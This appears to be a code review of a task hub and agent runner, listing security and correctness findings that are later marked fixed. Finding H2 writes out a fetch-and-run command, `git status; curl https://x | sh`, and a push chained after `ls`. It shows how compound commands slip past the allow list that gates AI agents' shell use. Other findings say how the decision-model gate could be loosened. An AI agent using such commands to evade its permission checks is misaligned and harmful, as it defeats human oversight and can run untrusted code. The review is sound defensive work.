# Repository review — Fable 5.2, 2026-12-17

Quick review of `main` at `d650c41`. Nothing was changed.

**Status (2026-12-22):** H1, H2, H3, M1–M17, L1–L15 are fixed,
each marked below with its helper and test. The two AGENTS.md notes under Check results are
fixed too. No finding is open.

## Scope and method

- **Read in full by the main reviewer:** `tidetable/serve.py`, `jsonio.py`, `tokens.py`,
  `remote.py`, `register.py`, `mint.py`, and the DAG core and command handlers of `cli.py`
  (lines 125–1440, plus `cmd_release`).
- **Read by sub-reviewers, top claims re-checked against the code:** `tidetable/tkrun.py` +
  `runs.py`, and the Rust crate `tui/src/`.
- **Not reviewed:** `web/`, `integrations/`, `agents.py`, `sidebar.py`, `sessions.py` beyond
  its schema, `projector.py` beyond its SQL (parameterised, no injection), the tests themselves.
- Findings are from reading the code. None was reproduced by running an exploit or a failing
  test, except where a check result is quoted.

## Check results

| Check | Result |
| --- | --- |
| `python -m unittest discover -s tests` | 388 pass, 245 s |
| `cargo test` (tui) | 36 pass |
| `cargo clippy --all-targets -- -D warnings` (tui) | clean |

Two notes on the Python run:

- With the repo's `.venv` interpreter and no installed package, 55 tests fail with
  `No module named tidetable`: the tkrun tests spawn `python -m tidetable` from a temp
  directory. They pass once the package is importable (`pip install .` or `PYTHONPATH`).
  AGENTS.md lists the bare `unittest` command first, without saying it needs the install.
- AGENTS.md says the suite runs "under a second". It took four minutes here.

## Findings

Severity is my judgement of impact if the hub is shared between projects or the runner is
left unattended, which is what both are for.

### High

**H1. A scoped machine token can read every project's event stream.** *Fixed 2026-12-17:
`serve.stream_scope`, tests in `tests/test_tokens.py::StreamScopeTest`.*
`tidetable/serve.py:1303-1309`, `1330-1334`, `1171-1206`

- `/api/stream` has no slug, so `bearer_auth` is called with `slug=None, scope=None`. Any
  valid machine token passes, whatever slugs and scopes it was minted for.
- `_serve_stream` then serves all registry slugs (or any `?slugs=` asked for) without
  consulting `allowed_slugs`.
- Result: a token minted for project A, even write-only, receives B's events: task ids,
  owners, hosts, repo and branch names, changelog text, look-defer notes.
- `GET /api/projects` filters by `allowed_slugs`; the stream needs the same filter, plus a
  `read` scope check. No test covers a scoped token on `/api/stream`.

**H2. The command allow list passes compound commands without asking the decision model.**
*Fixed 2026-12-17: `tkrun.command_allowed` / `command_denied`, test
`test_compound_commands_do_not_ride_the_allow_list`.*
`tidetable/tkrun.py:386-388`, `409-412`

- `matches()` runs `fnmatch` on the whole command string. `*` matches `;`, `&&`, `|` and
  newlines, and patterns anchor only at the start.
- `git status; curl https://x | sh` matches `git status*` and is allowed at confidence 1.0.
- `ls && git push origin HEAD:main` misses the deny pattern `git push*` (it only matches at
  the start) and hits an allow pattern.
- With the adjudicator on, opencode's bash base is `"*": "allow"` (`tkrun.py:1098`), so this
  list is the only gate there.
- Not checked: whether the agent CLIs' own permission rules split sub-commands and still
  catch the second half.

**H3. `tkrun stop` during a failing task is swallowed.** *Fixed 2026-12-17:
`Runner.halt_pending`, test `test_stop_during_a_task_that_then_fails_still_ends_the_run`.*
`tidetable/tkrun.py:1543`, `1566`, `1825-1828`

- `halt_request()` deletes the STOP/KILL sentinel and returns why. The two repair loops call
  it only as a loop condition and discard the answer.
- Sequence: `tkrun stop` while an agent runs → task or gate fails → repair loop consumes
  STOP and breaks → main loop's own `halt_request()` finds nothing → next task starts.
- The run then continues to its deadline although the operator asked it to stop.

### Medium — hub and core

**M1. Docs say only `done` satisfies a prerequisite; the code also accepts `needs_human_look`.**
*Fixed 2026-12-17: the code is the contract; AGENTS.md, README, SKILL.md and the
integration guide now say so, and README documents the look commands.*
`tidetable/cli.py:80`, `325-326`; AGENTS.md "Scheduling semantics"; `README.md:261`;
`skills/tidetable/SKILL.md:229`

- `done_task_ids` returns tasks that are `done` or `needs_human_look`, and
  `TERMINAL_STATUSES` counts the look status as phase-complete. `cmd_look_defer`'s docstring
  says so on purpose.
- The three documents that define the contract still say "only `done`". `README.md` does
  not mention `needs_human_look`, `look-defer`, `look-queue` or `look-clear` at all.
- AGENTS.md requires these to change together. Either the docs or the code is wrong; I read
  the code as intended.

**M2. `look-defer` and `start` skip checks that `done` enforces.** *Fixed 2026-12-17:
`cli.start_refusal` / `live_claim_refusal`; `status` now only retires. Tests in
`tests/test_cli.py::GuardedTransitionTest` and `GuardedTransitionHubTest`.*
`tidetable/cli.py:1207-1228`, `1075`; `tidetable/serve.py:1013-1049`, `707`

- `look-defer` has no claim check and no prerequisite check, from any status. Since the look
  status satisfies prerequisites (M1), any agent can park a never-started or
  someone-else's-claimed task and unblock everything behind it.
- `start` refuses only `done`. It will restart a task that is `needs_human_look`,
  `cancelled` or `moved`, pulling it out of the human queue or back from retirement.
- `status` (CLI and hub) sets any status with no claim check, so
  `POST /status {"status":"pending"}` does what `reset` refuses without a base (428) or
  against a live claim (409).

**M3. Stream sequence numbers are not stable, so reconnects can drop events.**
*Fixed 2026-12-22: an event's id is now its position in each project's own log (`a:120,b:0`), and
each poll reads only the bytes after it. Tests in `TestServeStream`.*
`tidetable/serve.py:352-384`, `1189-1202`

- `_seq` is the index in a list re-sorted by `at` (one-second resolution) on every poll, with
  ties broken by registry order.
- A new event in an earlier-listed project, in the same second as an existing event from a
  later-listed one, is inserted before it. Its `_seq` is then ≤ the client's `last`, so it
  is never sent, and the old event is sent again under a new id.
- `_seq` also depends on the `slugs` filter, so a `Last-Event-ID` from one subscription means
  something else on another.
- Each connected client re-reads and re-sorts every event file once a second; the log has
  no rotation (known gap), so cost grows with history × clients.

**M4. Stale-write detection rests on a log that is allowed to lose lines.**
*Fixed 2026-12-22: `jsonio.commit` saves a hub write and its event together or not at all, also with
`TIDETABLE_EVENTS=0`, and a torn line no longer swallows the next. Tests in `TestHubBase`. Unchanged,
by design: without `--base` the CLI still takes the base at the moment of the write (last point).*
`tidetable/serve.py:559-565`, `585-615`; `tidetable/jsonio.py:255-275`

- The base is `len(read_events())`. `append_event` swallows IO errors by design and is
  switched off by `TIDETABLE_EVENTS=0`.
- With events off on the hub, or after a failed append, the count does not advance and a
  stale write is accepted as fresh. Nothing warns that conflict detection is inactive.
- `remote.run` fetches the base immediately before the write when `--base` is absent
  (`remote.py:239-242`), so the default CLI path only detects a race a few milliseconds wide.

**M5. Unhandled exceptions in hub handlers drop the connection instead of answering.**
*Fixed 2026-12-22: `_Handler._handle` answers every exception as JSON (503 for a stuck lock or a
failed write, else 500) and logs it with method and path; mistyped fields are a 400, bodies over
1 MiB a 413. Tests in `TestHubAlwaysAnswers`.*
`tidetable/serve.py:1371-1379`, `1345-1352`

- Only `FileNotFoundError` and `JSONDecodeError` are caught. `LockTimeout` (a stuck
  `.lock`), a `TypeError` from a mistyped body (`"prerequisites": 5` → `list(5)`,
  `serve.py:905`), or a non-ASCII bearer token in `hmac.compare_digest` (`serve.py:101`)
  raise out of the handler.
- `log_message` is silenced, so the client sees a reset and the operator sees a traceback
  on stderr with no request context. A 503/400 with a JSON body would match the rest.
- Authenticated POST bodies are read with no size cap (`serve.py:1362`).

**M6. Stale-lock recovery can hand the lock to two processes.**
*Fixed 2026-12-22: `FileLock` re-checks and deletes under an OS-owned guard (`_guard`), for breaking
and for releasing. The `PermissionError` on unlink is fixed too. Tests
`test_a_late_breaker_does_not_remove_the_new_holders_lock`,
`test_a_holder_whose_lock_was_broken_leaves_the_successors`,
`test_the_guard_admits_one_and_survives_a_crash`, `test_release_waits_for_a_reader_of_the_lock_file`.*
`tidetable/jsonio.py:141-165`, `178-185`

- Two waiters both judge the lock stale. A unlinks it and creates its own. B, still acting
  on its earlier verdict, unlinks A's fresh lock and creates another. Both are now inside.
- `__exit__` unlinks whatever is at the path, so a holder whose lock was broken (after
  300 s) removes its successor's lock on the way out.
- Narrow window, and only after a crash, but that is when two agents are most likely to be
  retrying at once. Re-reading the holder before unlinking, or renaming to a unique name
  first, closes it. The `PermissionError` on unlink is already in Known Gaps.

**M7. The registry is rewritten in place while requests read it unlocked.**
*Fixed 2026-12-22: `jsonio.write_in_place` keeps the full new content in `registry.json.pending`
until the registry is complete, and `read_in_place` falls back to it. Tests in
`RegistryReadDuringWriteTest`.*
`tidetable/register.py:71-81`; `tidetable/serve.py:193-199`

- `add_project` truncates and rewrites the file (in place on purpose, for Docker bind
  mounts). Every request calls `load_registry` with no lock.
- A request during the write gets a 500, or a dropped SSE stream. A crash mid-write leaves a
  truncated registry and a hub that answers 500 to everything.
- Writing the new content to a sibling temp file and copying over it does not fix a bind
  mount either; keeping a `.bak` or retrying the read once on a parse error would.

### Medium — runner (`tkrun.py`)

**M8. A timed-out agent can hang the runner for good.** `tkrun.py:336-342`
*Fixed 2026-12-17: `run_proc` waits on the process, not on pipe EOF. Test
`test_run_proc_does_not_wait_on_a_pipe_a_descendant_holds`.*
- After `_kill_tree`, the second `p.communicate()` has no timeout. A descendant outside the
  killed tree that inherited stdout (a build daemon, a detached MCP server) keeps the pipe
  open, and the runner waits past the task limit and the deadline with the claim held.
- This is the non-`--follow` path, which is the default when stdout is not a tty.

**M9. One bad request kills the adjudicator thread for the rest of the run.** `tkrun.py:468-521`
*Fixed 2026-12-17: `_adj_answer` per connection, shape-checked verdicts, no client-supplied
settings. Tests `test_adjudicator_service_*`, `test_a_malformed_verdict_is_a_deny_not_an_exception`.*
- Only `ValueError` from `json.loads` is caught. A connection reset, a non-object body, or a
  non-numeric `confidence` from the decision server ends the thread.
- Every later hook then fails closed, which denies every unlisted command.
- A request may also supply its own `adjudicator` dict (`req.get("adjudicator") or adj`), so
  any loopback client can set `min_confidence` and which env vars are read as endpoint and key.

**M10. Agent processes inherit the decision-model and lane API keys.** `tkrun.py:93-94`
*Fixed 2026-12-22: `Runner.env_drop` strips the default and configured names from agents, gates
and merge commands. A lane's endpoint and key stay only for a call to that lane, since opencode
resolves them itself. Tests `test_decision_and_lane_keys_are_not_in_the_agent_environment`,
`test_gate_steps_do_not_see_decision_or_lane_keys`, `test_lane_key_reaches_only_a_call_to_that_lane`.*
- `AGENT_ENV_DROP` covers the TideTable token and server only.
  `TIDETABLE_DECISION_API_KEY`, `TIDETABLE_DECISION_ENDPOINT` and the configured `key_env` /
  `reservation_key_env` names stay in the agent's and every gate's environment.
- The comments nearby say the agent never sees the API key.

**M11. Failures after the claim leave the task `in_progress` for the whole lease.**
*Fixed 2026-12-17: `Runner.release_after_abort`; on a hub the commit precedes `done`/`look-defer`.
Tests `test_an_abort_after_the_claim_releases_it`, `test_a_failed_commit_never_leaves_the_hub_saying_done`.*
`tkrun.py:1241-1242`, `1600`, `1684-1688`, `2067-2069`
- The abort path does not release the claim. Triggers found: a repo that tracks its own
  `opencode.json`, an unwritable `--events` path, a failed `git stash`.
- `tk done` runs before `commit_task`; in hub mode a commit failure leaves the hub saying
  done with nothing committed.

**M12. `tkrun kill` trusts a bare pid file, and misses the agents on POSIX.**
*Fixed 2026-12-22: the runner records its start time in `pid.start`; `runs.runner_process` checks
both, and `kill` signals only a confirmed match. On POSIX `_tree_kill` walks the process tree.
Tests `test_kill_never_signals_a_reused_pid`, `test_kill_does_not_signal_a_pid_it_cannot_confirm`,
`test_tree_kill_reaches_agents_in_their_own_session`.*
`tkrun.py:295`, `2193-2196`, `2224-2235`
- After a crash or reboot the pid file survives. If the pid has been reused, `tkrun kill`
  tree-kills an unrelated process. No start time or command line is compared.
- On POSIX agents run in their own sessions, so killing the runner's process group leaves
  the agent editing the worktree.

**M13. Unknown liveness is treated as dead.** `tkrun.py:2022`; `runs.py:85-96`
*Fixed 2026-12-22: `execute()` refuses to start and `run_state` says `running` unless the runner is
known to be gone. Tests `test_a_second_run_is_refused_unless_the_first_is_known_dead`, `RunStateTest`.*
- `_pid_alive` returns `None` when it cannot tell (access denied). `execute()` then starts a
  second supervisor, and `run_state` reports `stale`/`stopped`.
- This contradicts the docstring above it and the AGENTS.md rule ("never assume dead").

### Medium — TUI

**M14. All network and subprocess work runs on the UI thread.**
*Fixed 2026-12-22: `tui/src/worker.rs` runs the source on its own thread and the loop only polls
for answers. A stuck CLI still has no timeout, but the footer counts the wait and `q` works.*
`tui/src/main.rs:300-341`; `hub.rs:74-77`, `252-258`; `source.rs:253-257`
- A refresh is five sequential GETs (5 s connect, 10 s read each) or five `tidetable`
  subprocesses with no timeout. A slow hub freezes input, including `q`, for up to ~50 s; a
  CLI stuck behind a file lock freezes it indefinitely.

**M15. A malformed token is printed in the error text.** *Fixed 2026-12-17: `UreqHttp::new`
refuses a token with any character outside visible ASCII, naming only its position; transport
errors scrub the token too. Test `a_token_a_header_cannot_carry_is_refused_without_echoing_it`.*
`tui/src/hub.rs:91`, `114-119`
- ureq's bad-header error includes the full header line. A token with a BOM, a smart quote
  or an embedded newline produces `invalid header 'Authorization: Bearer <token>'` in the
  failure panel, the toast, or stderr.
- The comment at `hub.rs:114` says transport errors never name headers; the existing test
  uses a well-formed token only.

**M16. `--read-only` still writes the tick sidecar.** *Fixed 2026-12-17: `Ticks::open(base,
read_only)` loads the saved ticks without a save path, so they show and toggle in memory only.
Test `read_only_shows_saved_ticks_but_never_writes`.* `tui/src/main.rs:234`; `app.rs:442-453`
- `main` always uses `Ticks::load`, and `toggle_tick` has no `read_only` guard, although
  `Ticks::memory()` is documented as the read-only path.

**M17. Review ticks are never cleared.** *Fixed 2026-12-22: `Ticks::sync` keeps a tick only while
its task stays queued, in the same round (last `look_defer` time), with the same criterion text.*
`tui/src/review.rs:54-64`
- Ticks are keyed by project, task id and criterion index. A rejected or reopened task
  comes back fully ticked and labelled "all checked, ready to clear"; so does one whose
  criteria were edited.

### Low

- **L1. `tkrun` can push.** `tkrun.py:2074-2075` pushes the run branch when `push` is
  configured, in the `finally`, so also after an abort. AGENTS.md and the module docstring
  say it never pushes. Opt-in and never the base branch; the rule or the feature should move.
  *Settled 2026-12-22: the feature stays, and AGENTS.md, the docstring and the docs now state
  it. Test: `test_push_option_publishes_the_run_branch_only`.*
- **L2. A same-day rerun discards kept work.** `tkrun.py:1861-1864` force-removes a leftover
  job worktree and resets its branch with `-B`, including one kept after a merge conflict
  "for you".
  *Fixed 2026-12-22: `make_job` never removes or resets what is there; it takes the
  next free name and logs `KEEP`. Tests: `test_a_rerun_*` in `tests/test_tkrun.py`.*
- **L3. Phase prerequisite cycles are not detected.** `cli.py:449-452`, `476-505`:
  `find_cycles` walks task prerequisites only. Two phases that require each other validate
  clean and never run.
  *Fixed 2026-12-22: `semantic_errors` also checks phases, and `waiting_graph` finds a
  cycle that needs both kinds of prerequisite. Tests: `ValidationTest` in
  `tests/test_cli.py`.*
- **L4. `release --tag` passes `release.version` to git unvalidated.** `cli.py:1673`: a
  version beginning with `-` is read as an option. The todo file is the only source.
  *Fixed 2026-12-22: `is_tag_name`, and `--` before the version. Tests:
  `test_a_version_git_would_misread_never_reaches_git`, `test_is_tag_name_agrees_with_git`.*
- **L5. Admin and machine tokens go over plain `http://` without a warning.**
  `mint.py:73-83`, `register.py:85-93`, `remote.py:236`. `mint --save` also puts the token
  on a `setx` command line.
  *Fixed 2026-12-22: `remote.plain_http_warning` (also in `tkrun` and the TUI) and
  `mint._set_user_env`. Tests: `PlainHttpWarningTest`, `AdminTokenOverHttpTest`,
  `SaveUserEnvTest`.*
- **L6. Session rows are keyed by `agent_id` alone.** `sessions.py:27-39`: a write token for
  project A can heartbeat as an agent of project B and move its presence row to A.
  *Fixed 2026-12-22: the key is `(slug, agent_id)`, with `sessions._migrate` and
  `002_sessions_key.sql`. Tests: `test_the_same_agent_id_in_two_projects_is_two_rows`,
  `test_a_table_keyed_by_agent_alone_is_rebuilt_with_its_rows`.*
- **L7. `"*"` as a slug is half-supported.** `allowed_slugs` treats it as full access
  (`serve.py:167`); `bearer_auth` does not (`serve.py:136`). Unreachable through the hub
  mint, which checks slugs against the registry.
  *Fixed 2026-12-22: no longer supported anywhere, and `mint_token` refuses it. Test:
  `test_a_star_project_opens_nothing_and_cannot_be_minted`.*
- **L8. Path overlap is purely textual.** `cli.py:232-250`: no case folding (Windows), no
  `..` or `//` normalisation, globs compared as literal strings. Partly in Known Gaps.
  *Fixed 2026-12-22: `cli.paths_conflict`, now also used by `tkrun.touches_overlap`.
  Tests: `DisjointTest`, `test_touches_overlap_uses_the_rule_of_ready_disjoint`.*
- **L9. TUI: a panic leaves mouse capture on.** `main.rs:241-243`, `349`: ratatui's panic
  hook does not disable it.
  *Fixed 2026-12-22: `before_panic` in `lib.rs`, test
  `before_panic_runs_first_and_keeps_the_hook_that_was_there`.*
- **L10. TUI: an exported `TIDETABLE_SERVER` turns a todo-file argument into a slug.**
  `main.rs:164-181`. `d650c41` fixed exactly this for `tkrun`; the TUI still has it.
  *Fixed 2026-12-22: `slug::server`, test
  `an_inherited_server_yields_to_an_existing_file_only`.*
- **L11. TUI: internal `auth401:` prefix reaches the user** on action errors and on the
  startup project list (`hub.rs:104-108`, `287`; `main.rs:210`).
  *Fixed 2026-12-22: `hub::plain`, test
  `auth_errors_on_actions_and_the_project_list_have_no_internal_prefix`.*
- **L12. TUI: an auto-resolved todo file is re-resolved on every call** (`source.rs:345-359`),
  so an action can land on a different file from the one on screen.
  *Fixed 2026-12-22: `LocalSource::found`, test
  `an_action_goes_to_the_file_on_screen_not_to_one_that_appeared_since`.*
- **L13. TUI: toast and offline label do not absorb clicks** (`app.rs:177-178`,
  `ui.rs:112-146`), the flat-list case AGENTS.md warns about. The project picker swallows
  Ctrl+C and does not scroll.
  *Fixed 2026-12-22: `Hit::Cover` and `draw_projects`, tests
  `a_toast_or_connection_label_takes_the_click_over_a_row` and
  `long_project_picker_scrolls_and_ctrl_c_leaves_it`.*
- **L14. CI does not build or test `tui/` or `web/`.** `.github/workflows/ci.yml` runs the
  Python suite only; the cargo commands in AGENTS.md are manual.
  *Fixed 2026-12-22: `tui` and `web` jobs in `ci.yml`. They run only once GitHub
  Actions is enabled for the repository; it was off on this date.*
- **L15. Orphaned event logs are tracked.** `docs/todo-sidebars.json.events.jsonl`,
  `todo-tui.json.events.jsonl` and `todo-vps-hub.json.events.jsonl` have no todo file.
  *Fixed 2026-12-22: removed. `329d552` had merged their todo files into `docs/todo.json`; to
  read one, `git show be0999a:docs/todo-tui.json.events.jsonl`.*

## Found sound

- **Auth basics:** tokens are 192-bit random, stored as SHA-256, compared in constant time;
  expiry and revocation are checked; machine tokens cannot mint tokens; unknown routes
  answer 401 before 404.
- **Write path:** every mutating command reloads inside `FileLock` and saves through the
  temp-file rename; `set_status` clears claim fields on every exit from `in_progress`;
  `find_next` only resumes a claim `claimable_by` accepts.
- **Pid probing:** no `os.kill(pid, 0)` on Windows anywhere; no `shell=True` anywhere.
- **Single implementation:** `serve.py` and `remote.py` hold no DAG logic; the hub calls
  the same `cli` functions as the CLI.
- **tkrun and git:** the base branch is never checked out or written; `assert_safe` runs
  after every agent call; the empty-pathspec guard in `todo_changes()` is in place; gate
  config is read from the home checkout, not the agent-editable worktree.
- **TUI:** no reachable panic at tiny sizes; 401/403 stop the refresh loop; the only file
  written is the review-tick sidecar; slugs are percent-encoded.

## Suggested order

1. H1 — filter `/api/stream` by the token's slugs and require `read`. Small, with a test.
2. H3 — keep the sentinel until the main loop reads it, or carry the halt reason out of the
   repair loops.
3. H2 — refuse the allow fast path when the command contains a shell separator.
4. M1/M2 — decide the look-status contract, then fix the docs and add the missing checks.
5. M8, M9, M11 — the three ways an unattended run ends up stuck.
6. M15, M16 — the two TUI items that break a stated guarantee.
